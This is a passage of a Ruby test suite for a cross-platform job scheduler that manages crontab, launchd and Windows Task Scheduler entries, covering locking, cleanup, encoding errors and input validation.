    launcher_dir = File.join(@config.data_dir, "launchers")
    FileUtils.mkdir_p(launcher_dir)
    legacy = File.join(launcher_dir, "chain-legacy.cmd")
    File.write(legacy, "@echo off\r\n")
    deletes = []
    capture = lambda do |*args, **_kwargs|
      if args[1] == "/Query"
        ["\"\\Klim\\chain-legacy\",\"Audit\",\"Ready\"\n", "", status]
      elsif args[1] == "/Delete"
        deletes << args[args.index("/TN") + 1]
        ["", "", status]
      else
        ["", "", status]
      end
    end

    Open3.stub(:capture3, capture) do
      assert AuditManager::Scheduler.new(@config, os: :windows).remove![:ok]
    end
    assert_equal ["\\Klim\\chain-legacy"], deletes
    refute_path_exists legacy
  end

  def test_windows_rejects_step_cron_expressions
    scheduler = AuditManager::Scheduler.new(@config, os: :windows)
    ["*/1 * * * *", "*/7 * * * *", "*/15 * * * *", "*/40 * * * *", "*/59 * * * *", "* */2 * * *"].each do |expr|
      reason = scheduler.cron_limitation(expr, :windows)
      refute_nil reason, "expected #{expr.inspect} to be rejected"
      assert_includes reason, "*/N"
      refute scheduler.cron_natively_supported?(expr, :windows)
    end

    File.write(@config.jobs_file, JSON.generate([
                                                  { "id" => "step-job", "name" => "Step", "enabled" => true,
                                                    "cron_expr" => "*/15 * * * *", "source_type" => "prompt", "agent_type" => "agy" }
                                                ]))
    status = Struct.new(:success?).new(true)
    commands = []
    capture = lambda do |*args, **_kwargs|
      commands << args
      ["", "", status]
    end
    Open3.stub(:capture3, capture) do
      result = AuditManager::Scheduler.new(@config, os: :windows).install!
      refute result[:ok]
      assert_includes result[:stderr], "*/N"
      refute commands.any? { |args| args.include?("/Create") }, "must not create a mis-scheduled task"
    end
    preview = AuditManager::Scheduler.new(@config, os: :windows).preview
    refute preview[:ok]
    assert_includes preview[:stderr], "*/N"
  end

  def test_windows_install_remove_and_status_hold_mutation_lock
    create_sample_job("sample-local-audit")
    scheduler = AuditManager::Scheduler.new(@config, os: :windows)
    lock_path = scheduler.send(:scheduler_mutation_lock_path)
    status = Struct.new(:success?).new(true)
    observed = []
    lock_held = lambda do
      File.open(lock_path, File::RDWR | File::CREAT, 0o600) do |file|
        !file.flock(File::LOCK_EX | File::LOCK_NB)
      end
    end
    capture = lambda do |*args, **_kwargs|
      if args.first == "schtasks"
        observed << [args[1], lock_held.call]
        out = args[1] == "/Query" ? "\"\\Klim\\klim-job-legacy\",\"Audit\",\"Ready\"\n" : ""
        [out, "", status]
      else
        ["", "", status]
      end
    end

    Open3.stub(:capture3, capture) do
      assert scheduler.install![:ok]
      assert scheduler.remove![:ok]
      assert scheduler.status[:ok]
    end
    assert(observed.any? { |op, held| op == "/Create" && held })
    assert(observed.any? { |op, held| op == "/Delete" && held })
    assert(observed.any? { |op, held| op == "/Query" && held })
    assert_path_exists lock_path
  end

  def test_windows_concurrent_installs_serialize_updates
    tasks = {}
    tasks_mutex = Mutex.new
    status = Struct.new(:success?).new(true)
    a_creating = Queue.new
    gate = Queue.new
    capture = lambda do |*args, **_kwargs|
      case args[1]
      when "/Create"
        name = args[args.index("/TN") + 1]
        if name == "\\Klim\\klim-job-job-a"
          a_creating << :creating
          gate.pop
        end
        tasks_mutex.synchronize { tasks[name] = true }
        ["", "", status]
      when "/Query"
        lines = tasks_mutex.synchronize { tasks.keys.map { |task_name| "\"#{task_name}\",Audit,Ready" } }
        ["#{lines.join("\n")}\n", "", status]
      when "/Delete"
        name = args[args.index("/TN") + 1]
        tasks_mutex.synchronize { tasks.delete(name) }
        ["", "", status]
      else
        ["", "", status]
      end
    end

    scheduler_a = AuditManager::Scheduler.new(@config, os: :windows)
    scheduler_b = AuditManager::Scheduler.new(@config, os: :windows)
    item_a = { "id" => "job-a", "cron_expr" => "0 1 * * *" }
    item_b = { "id" => "job-b", "cron_expr" => "0 2 * * *" }
    Open3.stub(:capture3, capture) do
      scheduler_a.stub(:scheduled_items, [[item_a, :job]]) do
        scheduler_b.stub(:scheduled_items, [[item_b, :job]]) do
          thread_a = Thread.new { scheduler_a.install! }
          a_creating.pop
          thread_b = Thread.new { scheduler_b.install! }
          sleep 0.1
          refute tasks.key?("\\Klim\\klim-job-job-b"), "B must wait for A's mutation lock"
          gate << :go
          Timeout.timeout(5) { [thread_a, thread_b].each(&:join) }
        end
      end
    end
    assert_equal ["\\Klim\\klim-job-job-b"], tasks.keys
  end

  def test_macos_install_and_remove_hold_mutation_lock_and_write_plists_atomically
    create_sample_job("sample-local-audit")
    scheduler = AuditManager::Scheduler.new(@config, os: :macos)
    lock_path = scheduler.send(:scheduler_mutation_lock_path)
    agents_dir = File.join(@tmp_dir, "launch-agents-locked")
    plist = File.join(agents_dir, "io.klim.sample-local-audit.plist")
    status = Struct.new(:success?).new(true)
    observed = []
    writes = []
    lock_held = lambda do
      File.open(lock_path, File::RDWR | File::CREAT, 0o600) do |file|
        !file.flock(File::LOCK_EX | File::LOCK_NB)
      end
    end
    capture = lambda do |*args, **_kwargs|
      observed << [args.first, lock_held.call] if args.first == "launchctl"
      ["", "", status]
    end
    original_write = AuditManager::AtomicFile.method(:write_text)
    write_spy = lambda do |path, content, **kwargs|
      writes << path
      original_write.call(path, content, **kwargs)
    end

    scheduler.stub(:launch_agents_dir, agents_dir) do
      Open3.stub(:capture3, capture) do
        AuditManager::AtomicFile.stub(:write_text, write_spy) do
          assert scheduler.install![:ok]
          assert_path_exists plist
          assert_includes File.read(plist), "io.klim.sample-local-audit"
          assert scheduler.remove![:ok]
        end
      end
    end
    assert_equal [plist], writes
    assert_equal 3, observed.size
    assert observed.all? { |_cmd, held| held }, "launchctl calls must run under the mutation lock"
    assert_path_exists lock_path
  end

  def test_linux_crontab_lock_is_stable_across_data_dirs
    other_config = AuditManager::Config.new(data_dir: File.join(@tmp_dir, "other-data"))
    path_a = AuditManager::Scheduler.new(@config, os: :linux).send(:linux_crontab_lock_path)
    path_b = AuditManager::Scheduler.new(other_config, os: :linux).send(:linux_crontab_lock_path)
    assert_equal path_a, path_b
    refute_includes path_a, @config.locks_dir
    assert_equal File.join(AuditManager::Platform.resolve_home.to_s, ".klim-linux-crontab.lock"), path_a
  end

  def test_scheduler_mutation_lock_is_stable_across_data_dirs
    other_config = AuditManager::Config.new(data_dir: File.join(@tmp_dir, "other-data"))
    %i[macos windows].each do |platform|
      path_a = AuditManager::Scheduler.new(@config, os: platform).send(:scheduler_mutation_lock_path)
      path_b = AuditManager::Scheduler.new(other_config, os: platform).send(:scheduler_mutation_lock_path)
      assert_equal path_a, path_b
      refute_includes path_a, @config.locks_dir
      assert_equal File.join(AuditManager::Platform.resolve_home.to_s, ".klim-#{platform}-scheduler.lock"), path_a
    end

    AuditManager::Platform.stub(:resolve_home, "") do
      err = assert_raises(AuditManager::ValidationError) do
        AuditManager::Scheduler.new(@config, os: :windows).send(:scheduler_mutation_lock_path)
      end
      assert_includes err.message, "HOME is not set"
    end
  end

  def test_windows_install_isolates_validation_error_and_continues_convergence
    scheduler = AuditManager::Scheduler.new(@config, os: :windows)
    bad_item = { "id" => "bad-job", "cron_expr" => "0 1 * * *" }
    good_item = { "id" => "good-job", "cron_expr" => "0 2 * * *" }
    status = Struct.new(:success?).new(true)
    commands = []
    capture = lambda do |*args, **_kwargs|
      commands << args
      out = if args[1] == "/Query"
              "\"\\Klim\\klim-job-bad-job\",\"Audit\",\"Ready\"\n\"\\Klim\\klim-job-stale\",\"Audit\",\"Ready\"\n"
            else
              ""
            end
      [out, "", status]
    end
    original_builder = scheduler.method(:build_schtasks_create_args)
    build_stub = lambda do |item, kind, **kwargs|
      raise AuditManager::ValidationError, "Windows Task Scheduler /TR exceeds 261 characters for job 'bad-job'" if item["id"] == "bad-job"

      original_builder.call(item, kind, **kwargs)
    end

    result = nil
    Open3.stub(:capture3, capture) do
      scheduler.stub(:scheduled_items, [[bad_item, :job], [good_item, :job]]) do
        scheduler.stub(:build_schtasks_create_args, build_stub) do
          result = scheduler.install!
        end
      end
    end

    refute result[:ok]
    assert_includes result[:stderr], "exceeds 261 characters"
    created = commands.select { |args| args[1] == "/Create" }.map { |args| args[args.index("/TN") + 1] }
    deleted = commands.select { |args| args[1] == "/Delete" }.map { |args| args[args.index("/TN") + 1] }
    assert_equal ["\\Klim\\klim-job-good-job"], created
    assert_includes deleted, "\\Klim\\klim-job-bad-job"
    assert_includes deleted, "\\Klim\\klim-job-stale"
  end

  def test_cron_env_value_preserves_percent_and_rejects_control_chars
    scheduler = AuditManager::Scheduler.new(@config, os: :linux)
    pct_dir = File.join(@tmp_dir, "100%dir")
    @config.stub(:data_dir, pct_dir) do
      create_sample_job("sample-local-audit")
      block = scheduler.preview[:stdout]
      refute_includes block, "KLIM_DATA_DIR="
      assert_includes block, "100\\%dir/cron-run.sh"
      assert_includes block, "100\\%dir/logs/cron.log"
      launcher = scheduler.send(:linux_launcher_content)
      assert_includes launcher, "export KLIM_DATA_DIR='#{pct_dir}'"
    end
    err = assert_raises(AuditManager::ValidationError) { scheduler.send(:cron_env_value, "bad\nvalue") }
    assert_includes err.message, "control characters"
  end

  def test_scheduler_backends_return_error_when_home_unavailable
    # Every backend must report an unresolvable HOME as { ok: false }
    # instead of raising ValidationError (which the Web UI turns into a
    # 500). Linux/Windows install already behaved this way; macOS
    # install/remove and Windows remove/status must match.
    create_sample_job("sample-local-audit")
    AuditManager::Platform.stub(:resolve_home, nil) do
      macos = AuditManager::Scheduler.new(@config, os: :macos)
      [macos.method(:install!), macos.method(:remove!), macos.method(:preview)].each do |op|
        result = op.call
        refute result[:ok], "#{op.name} must not raise when HOME is unavailable"
        assert_equal 1, result[:exit_code]
        assert_includes result[:stderr], "HOME is not set"
      end

      windows = AuditManager::Scheduler.new(@config, os: :windows)
      remove_result = windows.remove!
      refute remove_result[:ok]
      assert_equal 1, remove_result[:exit_code]
      assert_includes remove_result[:stderr], "HOME is not set"

      # Status hashes carry the message under :error, not :stderr.
      status_result = windows.status
      refute status_result[:ok]
      assert_includes status_result[:error], "HOME is not set"
    end
  end

  def test_scheduler_windows_preview_does_not_double_quote_tr
    spaced_config = AuditManager::Config.new(data_dir: File.join(@tmp_dir, "dir with spaces", "data"))
    spaced_config.bootstrap!
    AuditManager::JobStore.new(spaced_config).save({
                                                     "id" => "j1", "name" => "Spaced", "enabled" => true,
                                                     "repo_dir" => @repo_dir, "source_type" => "prompt",
                                                     "agent_type" => "agy", "audit_prompt" => "hi",
                                                     "timeout_sec" => 30, "cron_expr" => "0 2 * * *"
                                                   })

    preview = AuditManager::Scheduler.new(spaced_config, os: :windows).preview
    assert preview[:ok], preview[:stderr]
    assert_includes preview[:stdout], "/TR \""
    refute_includes preview[:stdout], "\"\"", "preview must not wrap the already-quoted /TR value in a second pair of quotes"
  end

  def test_scheduler_windows_delete_treats_capitalized_cannot_find_as_missing
    scheduler = AuditManager::Scheduler.new(@config, os: :windows)
    assert scheduler.send(:windows_task_missing_error?, "ERROR: The task does not exist: Cannot find the path specified.")
    assert scheduler.send(:windows_task_missing_error?, "ERROR: The system cannot find the file specified.")
    assert scheduler.send(:windows_task_missing_error?, "ERROR: The task does not exist")
    refute scheduler.send(:windows_task_missing_error?, "ERROR: Access is denied")
    refute scheduler.send(:windows_task_missing_error?, "ERROR: Cannot find user profile.")
    refute scheduler.send(:windows_task_missing_error?, "ERROR: The requested operation requires elevation (cannot find token).")
    refute scheduler.send(:windows_task_missing_error?, "ERROR: something else broke")

    ok_status = Struct.new(:success?).new(true)
    fail_status = Struct.new(:success?).new(false)
    capture = lambda do |*args, **_kwargs|
      if args.include?("/Query")
        ["\"\\Klim\\job-a\",\"Job A\"\n", "", ok_status]
      else
        ["", "ERROR: The task does not exist: Cannot find", fail_status]
      end
    end
    Open3.stub(:capture3, capture) do
      result = scheduler.remove!
      assert result[:ok], result.inspect
      assert_empty result[:stderr], "capitalized Cannot find must be treated as already-removed"
    end
  end

  def test_scheduler_cleanup_finds_files_under_glob_metacharacter_paths
    glob_config = AuditManager::Config.new(data_dir: File.join(@tmp_dir, "data[1]"))
    glob_config.bootstrap!
    windows = AuditManager::Scheduler.new(glob_config, os: :windows)
    stale_launcher = File.join(glob_config.data_dir, "launchers", "klim-job-stale.cmd")
    FileUtils.mkdir_p(File.dirname(stale_launcher))
    File.write(stale_launcher, "@echo off\n")
    windows.send(:cleanup_windows_launchers, [])
    refute_path_exists stale_launcher

    agents_dir = File.join(@tmp_dir, "agents[1]")
    FileUtils.mkdir_p(agents_dir)
    plist = File.join(agents_dir, "io.klim.old-job.plist")
    File.write(plist, "<plist/>")
    ok_status = Struct.new(:success?).new(true)
    capture = ->(*_args, **_kwargs) { ["", "", ok_status] }
    macos = AuditManager::Scheduler.new(glob_config, os: :macos)
    Open3.stub(:capture3, capture) do
      macos.stub(:launch_agents_dir, agents_dir) do
        result = macos.remove!
        assert result[:ok], result.inspect
        assert_includes result[:stdout], "Removed #{plist}"
      end
    end
    refute_path_exists plist
  end

  def test_scheduler_matching_child_paths_propagates_non_enoent_and_backends_rescue_it
    scheduler = AuditManager::Scheduler.new(@config, os: :macos)
    Dir.stub(:exist?, true) do
      Dir.stub(:children, ->(*) { raise Errno::ENOENT }) do
        assert_equal [], scheduler.send(:matching_child_paths, @tmp_dir, prefix: "io.klim.", suffix: ".plist")
      end
      Dir.stub(:children, ->(*) { raise Errno::EACCES, "Permission denied" }) do
        assert_raises(Errno::EACCES) do
          scheduler.send(:matching_child_paths, @tmp_dir, prefix: "io.klim.", suffix: ".plist")
        end
      end
    end

    agents_dir = File.join(@tmp_dir, "eacces-agents")
    FileUtils.mkdir_p(agents_dir)
    scheduler.stub(:launch_agents_dir, agents_dir) do
      scheduler.stub(:matching_child_paths, ->(*) { raise Errno::EACCES, "Permission denied" }) do
        install_res = scheduler.install!
        refute install_res[:ok]
        assert_equal 1, install_res[:exit_code]
        assert_includes install_res[:stderr], "Permission denied"
        assert_equal :launchd, install_res[:backend]
        assert_equal :macos, install_res[:platform]

        remove_res = scheduler.remove!
        refute remove_res[:ok]
        assert_equal 1, remove_res[:exit_code]
        assert_includes remove_res[:stderr], "Permission denied"
        assert_equal :launchd, remove_res[:backend]
        assert_equal :macos, remove_res[:platform]
      end
    end

    win = AuditManager::Scheduler.new(@config, os: :windows)
    ok_status = Struct.new(:success?).new(true)
    capture = ->(*_args, **_kwargs) { ["", "", ok_status] }
    Open3.stub(:capture3, capture) do
      win.stub(:cleanup_windows_launchers, ->(*) { raise Errno::EACCES, "Permission denied" }) do
        install_res = win.install!
        refute install_res[:ok]
        assert_equal 1, install_res[:exit_code]
        assert_includes install_res[:stderr], "Permission denied"
        assert_equal :task_scheduler, install_res[:backend]
        assert_equal :windows, install_res[:platform]

        remove_res = win.remove!
        refute remove_res[:ok]
        assert_equal 1, remove_res[:exit_code]
        assert_includes remove_res[:stderr], "Permission denied"
        assert_equal :task_scheduler, remove_res[:backend]
        assert_equal :windows, remove_res[:platform]
      end
    end
  end

  def test_scheduler_linux_install_remove_preview_rescue_system_call_errors
    linux = AuditManager::Scheduler.new(@config, os: :linux)
    AuditManager::AtomicFile.stub(:with_lock, ->(*_args, **_kwargs) { raise Errno::EACCES, "Permission denied" }) do
      install_res = linux.install!
      refute install_res[:ok]
      assert_equal 1, install_res[:exit_code]
      assert_includes install_res[:stderr], "Permission denied"
      assert_equal :crontab, install_res[:backend]
      assert_equal :linux, install_res[:platform]

      remove_res = linux.remove!
      refute remove_res[:ok]
      assert_equal 1, remove_res[:exit_code]
      assert_includes remove_res[:stderr], "Permission denied"
      assert_equal :crontab, remove_res[:backend]
      assert_equal :linux, remove_res[:platform]
    end

    AuditManager::AtomicFile.stub(:load_records, ->(*) { raise Errno::EACCES, "Permission denied" }) do
      preview = linux.preview
      refute preview[:ok]
      assert_equal 1, preview[:exit_code]
      assert_includes preview[:stderr], "Permission denied"
      assert_equal :crontab, preview[:backend]
      assert_equal :linux, preview[:platform]
    end
  end

  def test_scheduler_linux_crontab_io_rescues_system_call_errors
    linux = AuditManager::Scheduler.new(@config, os: :linux)
    Open3.stub(:capture3, ->(*_args, **_kwargs) { raise Errno::EACCES, "Permission denied" }) do
      install_res = linux.install!
      refute install_res[:ok]
      assert_equal 1, install_res[:exit_code]
      assert_includes install_res[:stderr], "Permission denied"
      assert_equal :crontab, install_res[:backend]
      assert_equal :linux, install_res[:platform]

      read = linux.send(:read_user_crontab)
      refute read[:ok]
      assert_equal "", read[:content]
      assert_includes read[:error], "Permission denied"

      write = linux.send(:write_user_crontab, "")
      refute write[:ok]
      assert_equal 1, write[:exit_code]
      assert_includes write[:stderr], "Permission denied"
      assert_equal :crontab, write[:backend]
      assert_equal :linux, write[:platform]
    end

    Open3.stub(:capture3, ->(*_args, **_kwargs) { raise Errno::ENOENT, "crontab missing" }) do
      read = linux.send(:read_user_crontab)
      refute read[:ok]
      assert_includes read[:error], "crontab missing"
      write = linux.send(:write_user_crontab, "")
      refute write[:ok]
      assert_includes write[:stderr], "crontab missing"
    end
  end

  def test_scheduler_linux_invalid_utf8_crontab_returns_actionable_error
    # A single non-UTF-8 byte in crontab -l output used to raise
    # Encoding::CompatibilityError from .strip in the dashboard/CLI (issue #268).
    linux = AuditManager::Scheduler.new(@config, os: :linux)
    bad_stdout = "# comment \xFF\xFE\n".dup.force_encoding(Encoding::UTF_8)
    ok_status = Struct.new(:success?).new(true)
    bad_capture = ->(*_args, **_kwargs) { [bad_stdout, "", ok_status] }
    write_calls = []

    Open3.stub(:capture3, bad_capture) do
      status = linux.status
      assert_equal false, status[:ok]
      assert_equal "", status[:content]
      assert_includes status[:error], "invalid UTF-8"
      assert_includes status[:error], "To fix"
      assert_equal :crontab, status[:backend]
      assert_equal :linux, status[:platform]

      read = linux.send(:read_user_crontab)
      assert_equal false, read[:ok]
      assert_equal "", read[:content]
      assert_includes read[:error], "invalid UTF-8"

      install_res = linux.install!
      assert_equal false, install_res[:ok]
      assert_equal 1, install_res[:exit_code]
      assert_includes install_res[:stderr], "invalid UTF-8"

      remove_res = linux.remove!
      assert_equal false, remove_res[:ok]
      assert_equal 1, remove_res[:exit_code]
      assert_includes remove_res[:stderr], "invalid UTF-8"
    end

    # No crontab write should ever be attempted when the read is undecodable.
    linux.stub(:write_user_crontab, ->(content) { write_calls << content }) do
      linux.stub(:read_user_crontab, { ok: true, content: bad_stdout }) do
        refute linux.install![:ok]
        refute linux.remove![:ok]
      end
    end
    assert_empty write_calls
  end

  def test_scheduler_linux_invalid_utf8_stderr_and_marker_helpers
    linux = AuditManager::Scheduler.new(@config, os: :linux)
    bad_stderr = "crontab: \xFF\xFE\n".dup.force_encoding(Encoding::UTF_8)
    fail_status = Struct.new(:success?, :exitstatus).new(false, 1)
    Open3.stub(:capture3, ->(*_args, **_kwargs) { ["", bad_stderr, fail_status] }) do
      # Stderr is scrubbed, not strictly validated: the real crontab error
      # survives instead of being masked by an invalid-UTF-8 message.
      status = linux.status
      assert_equal false, status[:ok]
      assert_predicate status[:error], :valid_encoding?
      assert_includes status[:error], "crontab:"
      refute_includes status[:error], "invalid UTF-8"

      read = linux.send(:read_user_crontab)
      assert_equal false, read[:ok]
      assert_predicate read[:error], :valid_encoding?
      assert_includes read[:error], "crontab:"
      refute_includes read[:error], "invalid UTF-8"

      write = linux.send(:write_user_crontab, "")
      assert_equal false, write[:ok]
      assert_predicate write[:stderr], :valid_encoding?
      assert_includes write[:stderr], "crontab:"
      refute_includes write[:stderr], "invalid UTF-8"
    end

    bad_line = "# comment \xFF\xFE\n".dup.force_encoding(Encoding::UTF_8)
    refute linux.send(:managed_begin?, bad_line)
    refute linux.send(:managed_end?, bad_line)
    assert_equal bad_line, linux.send(:strip_managed_block, bad_line)
  end

  def test_scheduler_previews_and_statuses_rescue_system_call_errors
    AuditManager::AtomicFile.stub(:load_records, ->(*) { raise Errno::EACCES, "Permission denied" }) do
      mac = AuditManager::Scheduler.new(@config, os: :macos)
      preview = mac.preview
      refute preview[:ok]
      assert_equal 1, preview[:exit_code]
      assert_includes preview[:stderr], "Permission denied"
      assert_equal :launchd, preview[:backend]
      assert_equal :macos, preview[:platform]

      windows = AuditManager::Scheduler.new(@config, os: :windows)
      win_preview = windows.preview
      refute win_preview[:ok]
      assert_equal 1, win_preview[:exit_code]
      assert_includes win_preview[:stderr], "Permission denied"
      assert_equal :task_scheduler, win_preview[:backend]
      assert_equal :windows, win_preview[:platform]
    end

    AuditManager::AtomicFile.stub(:with_lock, ->(*_args, **_kwargs) { raise Errno::EACCES, "Permission denied" }) do
      windows = AuditManager::Scheduler.new(@config, os: :windows)
      status = windows.status
      refute status[:ok]
      assert_equal "", status[:content]
      assert_includes status[:error], "Permission denied"
      assert_equal :task_scheduler, status[:backend]
      assert_equal :windows, status[:platform]
    end

    Open3.stub(:capture3, ->(*_args, **_kwargs) { raise Errno::EACCES, "Permission denied" }) do
      { linux: %i[crontab linux], macos: %i[launchd macos] }.each do |os, (backend, platform)|
        status = AuditManager::Scheduler.new(@config, os: os).status
        refute status[:ok]
        assert_equal "", status[:content]
        assert_includes status[:error], "Permission denied"
        assert_equal backend, status[:backend]
        assert_equal platform, status[:platform]
      end
    end
  end

  def test_scheduler_windows_preview_sanitizes_system_call_error_message
    windows = AuditManager::Scheduler.new(@config, os: :windows)
    raw = "Permission denied\r\n\x1b[31m\u200B"
    AuditManager::AtomicFile.stub(:load_records, ->(*) { raise Errno::EACCES, raw }) do
      preview = windows.preview
      refute preview[:ok]
      assert_equal "", preview[:stdout]
      assert_includes preview[:stderr], "Permission denied"
      refute_includes preview[:stderr], "\e"
      refute_includes preview[:stderr], "\n"
      refute_includes preview[:stderr], "\u200B"
      assert_equal AuditManager::LogSanitizer.sanitize_message("Permission denied - #{raw}"), preview[:stderr]
      assert_equal :task_scheduler, preview[:backend]
      assert_equal :windows, preview[:platform]
    end
  end

  def test_scheduler_cleanup_windows_launchers_matches_cmd_case_insensitively
    dir = File.join(@config.data_dir, AuditManager::Scheduler::WINDOWS_LAUNCHERS_DIR)
    FileUtils.mkdir_p(dir)
    stale_upper = File.join(dir, "klim-job-stale.CMD")
    active_mixed = File.join(dir, "klim-job-active.Cmd")
    File.write(stale_upper, "@echo off\r\n")
    File.write(active_mixed, "@echo off\r\n")

    win = AuditManager::Scheduler.new(@config, os: :windows)
    win.send(:cleanup_windows_launchers, ["klim-job-active"])

    refute_path_exists stale_upper
    assert_path_exists active_mixed
  end

  def test_scheduler_preview_linux_rescues_validation_error_from_env_value
    scheduler = AuditManager::Scheduler.new(@config, os: :linux)
    @config.stub(:data_dir, "/tmp/bad\ndata") do
      result = scheduler.preview
      refute result[:ok]
      assert_equal 1, result[:exit_code]
      assert_equal "", result[:stdout]
      assert_includes result[:stderr], "control characters"
      assert_equal :crontab, result[:backend]
      assert_equal :linux, result[:platform]
    end
  end

  def test_scheduler_class_level_parse_cron
    parsed = AuditManager::Scheduler.parse_cron("15 3 * * 1-5")
    assert_equal({ minute: "15", hour: "3", day: "*", month: "*", weekday: "1-5" }, parsed)
    assert AuditManager::Scheduler.valid_cron_expr?("0 2 * * *")
    refute AuditManager::Scheduler.valid_cron_expr?("99 2 * * *")
    assert_raises(AuditManager::ValidationError) { AuditManager::Scheduler.parse_cron("bad") }
  end

  def test_scheduler_linux_successful_crontab_write_tolerates_invalid_utf8_stderr
    linux = AuditManager::Scheduler.new(@config, os: :linux)
    bad_stderr = "crontab: warning \xFF\xFE\n".dup.force_encoding(Encoding::UTF_8)
    ok_status = Struct.new(:success?, :exitstatus).new(true, 0)

    Open3.stub(:capture3, ->(*_args, **_kwargs) { ["", bad_stderr, ok_status] }) do
      result = linux.send(:write_user_crontab, "# dummy\n")
      assert result[:ok]
      assert_equal "Updated user crontab.\n", result[:stdout]
      assert_predicate result[:stderr], :valid_encoding?
      assert_includes result[:stderr], "crontab: warning"
      refute_includes result[:stderr], "invalid UTF-8"
    end

    fail_status = Struct.new(:success?, :exitstatus).new(false, 1)
    Open3.stub(:capture3, ->(*_args, **_kwargs) { ["", bad_stderr, fail_status] }) do
      result = linux.send(:write_user_crontab, "# dummy\n")
      refute result[:ok]
      assert_predicate result[:stderr], :valid_encoding?
      assert_includes result[:stderr], "crontab: warning"
      refute_includes result[:stderr], "invalid UTF-8"
    end
  end

  def test_scheduler_linux_no_crontab_with_invalid_utf8_stderr_is_treated_as_empty
    linux = AuditManager::Scheduler.new(@config, os: :linux)
    bad_stderr = "no crontab for user\xFF\n".dup.force_encoding(Encoding::UTF_8)
    fail_status = Struct.new(:success?, :exitstatus).new(false, 1)

    Open3.stub(:capture3, ->(*_args, **_kwargs) { ["", bad_stderr, fail_status] }) do
      read = linux.send(:read_user_crontab)
      assert read[:ok]
      assert_equal "", read[:content]
    end
  end

  def test_scheduler_invalid_utf8_cron_expr_degrades_to_skip_and_fallback
    scheduler = AuditManager::Scheduler.new(@config, os: :linux)
    bad_expr = "0 2 * * *\xFF".dup.force_encoding(Encoding::UTF_8)

    refute AuditManager::Scheduler.valid_cron_expr?(bad_expr)
    refute scheduler.valid_cron_expr?(bad_expr)
    assert_kind_of String, scheduler.cron_limitation(bad_expr, :windows)
    assert_equal AuditManager::Config::DEFAULT_CRON_EXPR, scheduler.send(:validated_cron_expr, bad_expr)
  end

  def test_scheduler_macos_normalizes_non_utf8_launchctl_output
    mac = AuditManager::Scheduler.new(@config, os: :macos)
    ok_status = Struct.new(:success?).new(true)
    fail_status = Struct.new(:success?).new(false)
    bad_stdout = "PID Status Label\n1 0 io.klim.job \xFF\xFE\n".dup.force_encoding(Encoding::UTF_8)
    bad_stderr = "launchctl: \xFF\xFE failed\n".dup.force_encoding(Encoding::UTF_8)

    Open3.stub(:capture3, [bad_stdout, bad_stderr, ok_status]) do
      result = mac.send(:status_macos)
      assert result[:ok]
      assert_predicate result[:content], :valid_encoding?
      assert_includes result[:content], "io.klim.job"
    end

    Open3.stub(:capture3, ["", bad_stderr, fail_status]) do
      result = mac.send(:status_macos)
      refute result[:ok]
      assert_predicate result[:error], :valid_encoding?
      assert_includes result[:error], "launchctl:"
    end

    agents_dir = File.join(@tmp_dir, "launch-agents-utf8")
    FileUtils.mkdir_p(agents_dir)
    create_sample_job("sample-local-audit")
    Open3.stub(:capture3, ["", bad_stderr, fail_status]) do
      mac.stub(:launch_agents_dir, agents_dir) do
        result = mac.install!
        refute result[:ok]
        assert_predicate result[:stderr], :valid_encoding?
        assert_includes result[:stderr], "launchctl:"
      end
    end

    Open3.stub(:capture3, ->(*_args, **_kwargs) { raise Encoding::CompatibilityError, "incompatible encoding" }) do
      result = mac.send(:status_macos)
      refute result[:ok]
      assert_includes result[:error], "incompatible encoding"
    end
  end

  def test_scheduler_windows_normalizes_non_utf8_schtasks_output
    win = AuditManager::Scheduler.new(@config, os: :windows)
    ok_status = Struct.new(:success?).new(true)
    fail_status = Struct.new(:success?).new(false)
    bad_stdout = "Folder: \\Klim\nTaskName: \\Klim\\job-a \xFF\xFE\n".dup.force_encoding(Encoding::UTF_8)
    bad_stderr = "ERROR: \xFF\xFE Access is denied\n".dup.force_encoding(Encoding::UTF_8)

    Open3.stub(:capture3, [bad_stdout, bad_stderr, ok_status]) do
      result = win.send(:status_windows)
      assert result[:ok]
      assert_predicate result[:content], :valid_encoding?
      assert_includes result[:content], "\\Klim\\job-a"
    end

    Open3.stub(:capture3, ["", bad_stderr, fail_status]) do
      result = win.send(:status_windows)
      refute result[:ok]
      assert_predicate result[:error], :valid_encoding?
      assert_includes result[:error], "Access is denied"
    end

    create_sample_job("sample-local-audit")
    csv_out = "\"TaskName\",\"Status\"\n\"\\Klim\\job-a\",\"Ready\"\n\xFF\xFE\n".dup.force_encoding(Encoding::UTF_8)
    capture = lambda do |*args, **_kwargs|
      if args.include?("/Query")
        [csv_out, "", ok_status]
      elsif args.include?("/Create")
        [bad_stdout, "", ok_status]
      else
        ["", bad_stderr, fail_status]
      end
    end
    Open3.stub(:capture3, capture) do
      result = win.install!
      assert_predicate result[:stderr], :valid_encoding?, result[:stderr].inspect
      assert_includes result[:stderr], "Access is denied"
      result = win.remove!
      assert_predicate result[:stderr], :valid_encoding?, result[:stderr].inspect
    end

    Open3.stub(:capture3, ->(*_args, **_kwargs) { raise ArgumentError, "invalid byte sequence in UTF-8" }) do
      result = win.send(:status_windows)
      refute result[:ok]
      assert_includes result[:error], "invalid byte sequence"
    end
  end

  def test_scheduler_supports_injected_command_runner
    calls = []
    ok_status = Struct.new(:success?, :exitstatus).new(true, 0)
    fake_runner = lambda do |*args, **kwargs|
      calls << [args, kwargs]
      case args
      when ["crontab", "-l"]
        ["# BEGIN KLIM MANAGED BLOCK\n# END KLIM MANAGED BLOCK\n", "", ok_status]
      when ["launchctl", "list"]
        ["-\t0\tio.klim.sample\n-\t0\tcom.apple.other\n", "", ok_status]
      else
        ["", "", ok_status]
      end
    end

    linux_sched = AuditManager::Scheduler.new(@config, os: :linux, command_runner: fake_runner)
    linux_status = linux_sched.status
    assert_equal true, linux_status[:ok]
    assert_includes linux_status[:content], "BEGIN KLIM MANAGED BLOCK"

    mac_sched = AuditManager::Scheduler.new(@config, os: :macos, command_runner: fake_runner)
    mac_status = mac_sched.status
    assert_equal true, mac_status[:ok]
    assert_includes mac_status[:content], "io.klim.sample"
    refute_includes mac_status[:content], "com.apple.other"

    assert_equal [["crontab", "-l"], ["launchctl", "list"]], calls.map(&:first)
  end

  def test_scheduler_linux_install_removes_orphan_launcher_on_fresh_install_failure
    create_sample_job("sample-local-audit")
    scheduler = AuditManager::Scheduler.new(@config, os: :linux)
    launcher_path = File.join(@config.data_dir, "cron-run.sh")
    refute_path_exists launcher_path

    failed_write = lambda do |_content|
      { ok: false, exit_code: 1, stdout: "", stderr: "crontab write failed", backend: :crontab, platform: :linux }
    end

    # Fresh install failure must not leave an orphan cron-run.sh behind.
